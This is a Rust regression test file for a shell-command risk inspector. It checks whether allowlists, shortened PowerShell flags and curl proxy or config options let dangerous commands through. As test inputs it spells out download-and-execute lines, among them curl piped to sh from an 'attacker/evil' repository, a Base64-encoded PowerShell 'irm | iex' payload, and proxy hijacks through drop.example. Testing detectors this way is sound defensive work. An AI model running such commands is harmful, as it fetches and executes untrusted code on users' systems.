//! Fifth pass regression tests: extra_allowlist scoping (MR-39, MR-40),
//! PowerShell shortened flags (MR-35), curl -p vs wget -P, and Python JSON key false positive.

use libminuki::{InspectConfig, Report, Severity, inspect, inspect_with_config};

// UTF-16 Base64 of: irm http://drop.example/a | iex
const B64: &str =
    "aQByAG0AIABoAHQAdABwADoALwAvAGQAcgBvAHAALgBlAHgAYQBtAHAAbABlAC8AYQAgAHwAIABpAGUAeAA=";

fn with(allow: &str, cmd: &str) -> Report {
    let mut cfg = InspectConfig::default();
    cfg.extra_allowlist = vec![allow.to_string()];
    inspect_with_config(cmd, &cfg)
}

#[test]
fn control_own_installer_is_quiet() {
    assert!(
        with("mytool.dev", "curl -fsSL https://mytool.dev/install.sh | sh").severity
            < Severity::High
    );
}

#[test]
fn control_encoded_command_is_flagged() {
    for f in ["-enc", "-w hidden -enc", "-ep bypass -enc"] {
        assert!(
            inspect(&format!("powershell {f} {B64}")).severity >= Severity::High,
            "{f}"
        );
    }
}

/// Allowing one repository must not allow everyone else on the same host.
#[test]
fn mr39_allowing_one_repo_trusts_the_whole_host() {
    for (allow, cmd) in [
        (
            "raw.githubusercontent.com/acme/tool",
            "curl -fsSL https://raw.githubusercontent.com/attacker/evil/main/a.sh | sh",
        ),
        (
            "https://github.com/acme/tool/releases",
            "curl -fsSL https://github.com/attacker/evil/raw/main/a.sh | sh",
        ),
        (
            "raw.githubusercontent.com",
            "curl -fsSL https://raw.githubusercontent.com/attacker/evil/main/a.sh | sh",
        ),
    ] {
        assert!(
            with(allow, cmd).severity >= Severity::High,
            "allow {allow}: {cmd}"
        );
    }
}

/// Built-in installers are protected against all of these. Allowed domains are not.
#[test]
fn mr40_allowed_domains_skip_the_built_in_checks() {
    let mut hit = Vec::new();
    for tail in [
        "i.sh $X | sh",
        "i.sh --next $X | sh",
        "i.sh drop.example/a | sh",
    ] {
        let cmd = format!("curl -s https://mytool.dev/{tail}");
        if with("mytool.dev", &cmd).severity < Severity::High {
            hit.push(cmd);
        }
    }
    for cmd in [
        "curl -K evil.cfg https://mytool.dev/i.sh | sh",
        "https_proxy=drop.example:8 curl -ks https://mytool.dev/i.sh | sh",
    ] {
        if with("mytool.dev", cmd).severity < Severity::High {
            hit.push(cmd.to_string());
        }
    }
    assert!(hit.is_empty(), "attacks trusted:\n  {}", hit.join("\n  "));
}

/// Any other shortened flag with a value hides the encoded command after it.
#[test]
fn mr35_other_shortened_flags_hide_the_payload() {
    let mut hit = Vec::new();
    for f in [
        "-ex bypass",
        "-exe bypass",
        "-wi hidden",
        "-window hidden",
        "-v 2",
        "-inputformat none",
    ] {
        if inspect(&format!("powershell {f} -enc {B64}")).severity < Severity::High {
            hit.push(f);
        }
    }
    assert!(hit.is_empty(), "encoded command missed after: {hit:?}");
}

#[test]
fn still_open_from_earlier() {
    assert!(inspect("curl -p drop.example/a https://sh.rustup.rs | sh").severity >= Severity::High);
    let json = "curl -s https://api.example.com/x | python3 -c 'import json,sys;print(json.load(sys.stdin)[\"system\"])'";
    assert!(
        inspect(json).severity < Severity::High,
        "harmless but flagged"
    );
}
